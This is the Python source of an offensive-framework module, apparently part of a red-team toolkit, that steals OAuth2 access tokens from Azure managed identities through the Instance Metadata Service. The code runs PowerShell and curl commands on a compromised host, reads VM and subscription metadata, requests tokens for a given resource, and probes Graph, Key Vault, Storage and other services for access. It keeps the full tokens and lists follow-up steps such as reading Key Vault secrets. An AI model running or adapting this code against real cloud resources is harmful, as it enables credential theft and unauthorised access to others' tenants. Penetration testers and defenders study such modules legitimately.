"""
winxploit.modules.ad.azure.managed_identity - Azure Managed Identity Abuse
============================================================================

Steals access tokens from Azure managed identities on Azure VMs
and other Azure services via the Instance Metadata Service (IMDS).

The IMDS endpoint (169.254.169.254) provides OAuth2 tokens for
any managed identity assigned to the resource, without authentication.

MITRE ATT&CK: T1552.005 (Unsecured Credentials: Cloud Instance Metadata API)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import json
import logging
from base64 import b64decode
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import CheckResult, ModuleResult
from winxploit.utils.locale import sanitize_command_arg

_logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# IMDS base URL.
_IMDS_BASE = "http://169.254.169.254"

# Instance metadata URL.
_IMDS_INSTANCE_URL = (
    f"{_IMDS_BASE}/metadata/instance?api-version=2021-02-01"
)

# OAuth2 token URL template.
_IMDS_TOKEN_URL = (
    f"{_IMDS_BASE}/metadata/identity/oauth2/token"
    "?api-version=2018-02-01&resource={resource}"
)

# Token URL with client_id for user-assigned managed identity.
_IMDS_TOKEN_URL_CLIENT = (
    f"{_IMDS_BASE}/metadata/identity/oauth2/token"
    "?api-version=2018-02-01&resource={resource}&client_id={client_id}"
)

# Common Azure resource URLs to enumerate.
_COMMON_RESOURCES = [
    ("Microsoft Graph", "https://graph.microsoft.com"),
    ("Azure Resource Manager", "https://management.azure.com"),
    ("Azure Key Vault", "https://vault.azure.net"),
    ("Azure Storage", "https://storage.azure.com"),
    ("Azure SQL Database", "https://database.windows.net"),
    ("Azure Data Lake", "https://datalake.azure.net"),
    ("Azure Service Bus", "https://servicebus.azure.net"),
    ("Azure Event Hubs", "https://eventhubs.azure.net"),
    ("Azure Log Analytics", "https://api.loganalytics.io"),
    ("Office 365 Exchange", "https://outlook.office365.com"),
]

# Required IMDS header.
_IMDS_HEADER = "Metadata: true"


class ManagedIdentityAbuse(BaseModule):
    """Steal access tokens from Azure managed identities via IMDS.

    The Instance Metadata Service (IMDS) at 169.254.169.254 provides
    OAuth2 tokens for any managed identity assigned to the Azure
    resource, without requiring authentication or credentials.

    Typical usage::

        use ad/azure/managed_identity
        set SESSION 1
        set RESOURCE https://graph.microsoft.com
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/azure/managed_identity"
    description = (
        "Steal OAuth2 access tokens from Azure managed identities "
        "via the Instance Metadata Service (IMDS) at 169.254.169.254"
    )
    authors = [
        "Karl Fosaaen (@kfosaaen)",
        "NetSPI",
        "Hackchive Labs",
    ]
    references = [
        "https://learn.microsoft.com/en-us/entra/identity/managed-identities-azure-resources/",
        "https://www.netspi.com/blog/technical-blog/cloud-penetration-testing/azure-managed-identity-attack/",
        "https://attack.mitre.org/techniques/T1552/005/",
    ]
    mitre_attack = ["T1552.005"]
    target_os = ["Windows", "Linux"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "HTTP request to 169.254.169.254 (IMDS -- link-local, not routed)",
        "No authentication required, minimal logging",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session ID to the Azure VM or service",
            option_type=OptionType.INTEGER,
            required=True,
        )
        self.register_option(
            name="RESOURCE",
            description="Target Azure resource URL for access token",
            option_type=OptionType.STRING,
            required=True,
            default="https://graph.microsoft.com",
        )
        self.register_option(
            name="CLIENT_ID",
            description="Client ID for user-assigned managed identity (optional)",
            option_type=OptionType.STRING,
            required=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Test IMDS reachability to confirm we are on an Azure resource."""
        try:
            ps_cmd = (
                "try { "
                "$resp = Invoke-WebRequest -Uri "
                f"'{_IMDS_INSTANCE_URL}' "
                "-Headers @{Metadata='true'} "
                "-UseBasicParsing -TimeoutSec 5 -ErrorAction Stop; "
                "Write-Output \"IMDS_OK:$($resp.StatusCode)\" "
                "} catch { Write-Output \"IMDS_FAIL:$($_.Exception.Message)\" }"
            )

            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_cmd}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "IMDS_OK:" in raw:
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details=(
                        "IMDS endpoint (169.254.169.254) is reachable. "
                        "This machine is an Azure resource with potential "
                        "managed identity access."
                    ),
                )

            # Try curl fallback (for Linux targets).
            curl_cmd = (
                'curl -s -o /dev/null -w "%{http_code}" '
                '-H "Metadata: true" '
                f'"{_IMDS_INSTANCE_URL}" 2>/dev/null || echo CURL_FAIL'
            )

            result = await session.execute(curl_cmd)
            raw = result if isinstance(result, str) else result.stdout

            if raw.strip() == "200":
                return CheckResult.likely_vulnerable(
                    confidence=0.95,
                    details=(
                        "IMDS endpoint reachable via curl. "
                        "Managed identity token theft should be possible."
                    ),
                )

            return CheckResult(
                vulnerable=False,
                confidence=0.8,
                details=(
                    "IMDS endpoint not reachable -- "
                    "machine may not be an Azure resource or IMDS is blocked"
                ),
                requirements=[
                    "Azure VM, App Service, Container Instance, or other Azure resource",
                    "IMDS endpoint (169.254.169.254) must be reachable",
                ],
            )

        except Exception as exc:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details=f"IMDS reachability check failed: {exc}",
                requirements=["Active session to Azure resource"],
            )

    async def run(self, session: Any) -> ModuleResult:
        """Steal managed identity tokens via IMDS."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []

        resource = sanitize_command_arg(self.get_option("RESOURCE"))
        client_id = self.get_option("CLIENT_ID")
        if client_id:
            client_id = sanitize_command_arg(client_id)

        output_lines.append("=" * 72)
        output_lines.append("  Azure Managed Identity Token Theft")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Resource:   {resource}")
        if client_id:
            output_lines.append(f"  Client ID:  {client_id}")
        output_lines.append("")

        structured: dict[str, Any] = {
            "resource": resource,
            "client_id": client_id,
            "instance_info": {},
            "tokens": [],
            "accessible_resources": [],
        }

        try:
            # ---------------------------------------------------------------
            # Phase 1: Instance metadata
            # ---------------------------------------------------------------
            output_lines.append("[*] Phase 1: Instance metadata enumeration ...")
            output_lines.append("")
            await self._enumerate_instance(session, output_lines, structured)

            # ---------------------------------------------------------------
            # Phase 2: Token request for specified resource
            # ---------------------------------------------------------------
            output_lines.append("[*] Phase 2: Access token request ...")
            output_lines.append("")
            await self._request_token(
                session, resource, client_id, output_lines, structured,
            )

            # ---------------------------------------------------------------
            # Phase 3: Enumerate accessible resources
            # ---------------------------------------------------------------
            output_lines.append("[*] Phase 3: Enumerating accessible resources ...")
            output_lines.append("")
            await self._enumerate_resources(
                session, client_id, output_lines, structured,
            )

            # ---------------------------------------------------------------
            # Summary
            # ---------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  MANAGED IDENTITY RESULTS")
            output_lines.append("=" * 72)

            instance = structured.get("instance_info", {})
            if instance.get("vm_name"):
                output_lines.append(f"  VM name:              {instance['vm_name']}")
            if instance.get("resource_group"):
                output_lines.append(f"  Resource group:       {instance['resource_group']}")
            if instance.get("subscription_id"):
                output_lines.append(f"  Subscription:         {instance['subscription_id']}")

            n_tokens = len(structured.get("tokens", []))
            output_lines.append(f"  Tokens extracted:     {n_tokens}")

            accessible = structured.get("accessible_resources", [])
            output_lines.append(f"  Accessible resources: {len(accessible)}")
            for res_name in accessible:
                output_lines.append(f"    - {res_name}")

            output_lines.append("")
            output_lines.append("  Usage:")
            output_lines.append(
                "    - Use tokens with Azure CLI: az account get-access-token"
            )
            output_lines.append(
                "    - Use tokens with REST API: Authorization: Bearer <token>"
            )
            output_lines.append(
                "    - Enumerate Azure resources: az resource list"
            )
            output_lines.append(
                "    - Access Key Vault secrets: az keyvault secret list"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            _logger.error("Managed identity abuse failed: %s", exc)
            return ModuleResult.failure(
                error=f"Managed identity abuse failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            mitre_techniques_used=["T1552.005"],
            next_recommended=[
                "ad/azure/enumerator",
                "ad/azure/prt_theft",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Phase 1: Instance metadata
    # ======================================================================

    async def _enumerate_instance(
        self,
        session: Any,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Enumerate instance metadata from IMDS."""
        ps_cmd = (
            "try { "
            "$resp = Invoke-WebRequest -Uri "
            f"'{_IMDS_INSTANCE_URL}' "
            "-Headers @{Metadata='true'} "
            "-UseBasicParsing -TimeoutSec 10 -ErrorAction Stop; "
            "Write-Output $resp.Content "
            "} catch { Write-Output \"IMDS_ERROR:$($_.Exception.Message)\" }"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_cmd}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "IMDS_ERROR:" in raw:
                output_lines.append(f"  [-] IMDS query failed: {raw}")
                return

            try:
                metadata = json.loads(raw.strip())
            except (json.JSONDecodeError, ValueError):
                output_lines.append("  [-] Could not parse instance metadata response")
                return

            compute = metadata.get("compute", {})
            instance_info = {
                "vm_name": compute.get("name", ""),
                "vm_id": compute.get("vmId", ""),
                "resource_group": compute.get("resourceGroupName", ""),
                "subscription_id": compute.get("subscriptionId", ""),
                "location": compute.get("location", ""),
                "vm_size": compute.get("vmSize", ""),
                "os_type": compute.get("osType", ""),
                "publisher": compute.get("publisher", ""),
                "offer": compute.get("offer", ""),
                "sku": compute.get("sku", ""),
                "tags": compute.get("tags", ""),
            }
            structured["instance_info"] = instance_info

            output_lines.append(f"  [+] VM name:          {instance_info['vm_name']}")
            output_lines.append(f"  [+] VM ID:            {instance_info['vm_id']}")
            output_lines.append(f"  [+] Resource group:   {instance_info['resource_group']}")
            output_lines.append(f"  [+] Subscription:     {instance_info['subscription_id']}")
            output_lines.append(f"  [+] Location:         {instance_info['location']}")
            output_lines.append(f"  [+] VM size:          {instance_info['vm_size']}")
            output_lines.append(f"  [+] OS type:          {instance_info['os_type']}")

            if instance_info.get("tags"):
                output_lines.append(f"  [+] Tags:             {instance_info['tags']}")

        except Exception as exc:
            output_lines.append(f"  [!] Instance metadata error: {exc}")
            _logger.debug("Instance metadata failed: %s", exc, exc_info=True)

        output_lines.append("")

    # ======================================================================
    # Phase 2: Token request
    # ======================================================================

    async def _request_token(
        self,
        session: Any,
        resource: str,
        client_id: str | None,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Request an access token for the specified resource."""
        if client_id:
            token_url = _IMDS_TOKEN_URL_CLIENT.format(
                resource=resource, client_id=client_id,
            )
        else:
            token_url = _IMDS_TOKEN_URL.format(resource=resource)

        output_lines.append(f"  [*] Requesting token for: {resource}")

        ps_cmd = (
            "try { "
            f"$resp = Invoke-WebRequest -Uri '{token_url}' "
            "-Headers @{Metadata='true'} "
            "-UseBasicParsing -TimeoutSec 10 -ErrorAction Stop; "
            "Write-Output $resp.Content "
            "} catch { Write-Output \"TOKEN_ERROR:$($_.Exception.Message)\" }"
        )

        try:
            result = await session.execute(
                f'powershell.exe -NoProfile -NonInteractive -Command "{ps_cmd}"'
            )
            raw = result if isinstance(result, str) else result.stdout

            if "TOKEN_ERROR:" in raw:
                error_msg = raw.split("TOKEN_ERROR:", 1)[-1].strip()
                output_lines.append(f"  [-] Token request failed: {error_msg}")

                if "identity not found" in error_msg.lower():
                    output_lines.append(
                        "  [!] No managed identity assigned to this resource"
                    )
                return

            try:
                token_data = json.loads(raw.strip())
            except (json.JSONDecodeError, ValueError):
                output_lines.append("  [-] Could not parse token response")
                return

            access_token = token_data.get("access_token", "")
            token_type = token_data.get("token_type", "")
            expires_on = token_data.get("expires_on", "")
            token_resource = token_data.get("resource", resource)

            if not access_token:
                output_lines.append("  [-] No access token in response")
                return

            output_lines.append(f"  [+] Access token obtained for {token_resource}!")
            output_lines.append(f"      Token type:  {token_type}")
            output_lines.append(f"      Expires on:  {expires_on}")
            output_lines.append(f"      Token (first 40 chars): {access_token[:40]}...")

            # Decode JWT payload to extract claims.
            claims = _decode_jwt_payload(access_token)
            if claims:
                output_lines.append("")
                output_lines.append("  [+] JWT claims:")
                for claim_key in ("oid", "sub", "aud", "iss", "exp", "appid", "xms_mirid"):
                    if claim_key in claims:
                        output_lines.append(f"      {claim_key}: {claims[claim_key]}")

            token_info = {
                "resource": token_resource,
                "access_token": access_token,
                "token_type": token_type,
                "expires_on": expires_on,
                "claims": claims,
            }
            structured["tokens"].append(token_info)

        except Exception as exc:
            output_lines.append(f"  [!] Token request error: {exc}")
            _logger.debug("Token request failed: %s", exc, exc_info=True)

        output_lines.append("")

    # ======================================================================
    # Phase 3: Resource enumeration
    # ======================================================================

    async def _enumerate_resources(
        self,
        session: Any,
        client_id: str | None,
        output_lines: list[str],
        structured: dict[str, Any],
    ) -> None:
        """Enumerate which Azure resources the managed identity can access."""
        output_lines.append("  [*] Testing token requests for common Azure resources ...")
        output_lines.append("")

        for res_name, res_url in _COMMON_RESOURCES:
            if client_id:
                token_url = _IMDS_TOKEN_URL_CLIENT.format(
                    resource=res_url, client_id=client_id,
                )
            else:
                token_url = _IMDS_TOKEN_URL.format(resource=res_url)

            ps_cmd = (
                "try { "
                f"$resp = Invoke-WebRequest -Uri '{token_url}' "
                "-Headers @{Metadata='true'} "
                "-UseBasicParsing -TimeoutSec 5 -ErrorAction Stop; "
                "$json = $resp.Content | ConvertFrom-Json; "
                "if ($json.access_token) { Write-Output 'TOKEN_OK' } "
                "else { Write-Output 'TOKEN_EMPTY' } "
                "} catch { Write-Output 'TOKEN_FAIL' }"
            )

            try:
                result = await session.execute(
                    f'powershell.exe -NoProfile -NonInteractive -Command "{ps_cmd}"'
                )
                raw = result if isinstance(result, str) else result.stdout

                if "TOKEN_OK" in raw:
                    structured["accessible_resources"].append(res_name)
                    output_lines.append(f"  [+] {res_name}: ACCESSIBLE ({res_url})")
                else:
                    output_lines.append(f"  [-] {res_name}: not accessible")

            except Exception as exc:
                output_lines.append(f"  [!] {res_name}: error ({exc})")

        output_lines.append("")


# ---------------------------------------------------------------------------
# Module-level helper functions
# ---------------------------------------------------------------------------


def _decode_jwt_payload(token: str) -> dict[str, Any]:
    """Decode the payload section of a JWT access token.

    Does not verify the signature -- only extracts claims for
    informational purposes.

    Args:
        token: A JWT string in ``header.payload.signature`` format.

    Returns:
        Dictionary of claims, or empty dict on failure.
    """
    try:
        parts = token.split(".")
        if len(parts) < 2:
            return {}

        payload = parts[1]

        # Add padding if needed.
        padding = 4 - len(payload) % 4
        if padding != 4:
            payload += "=" * padding

        decoded = b64decode(payload)
        return json.loads(decoded)  # type: ignore[no-any-return]

    except Exception:
        _logger.debug("JWT decode failed", exc_info=True)
        return {}
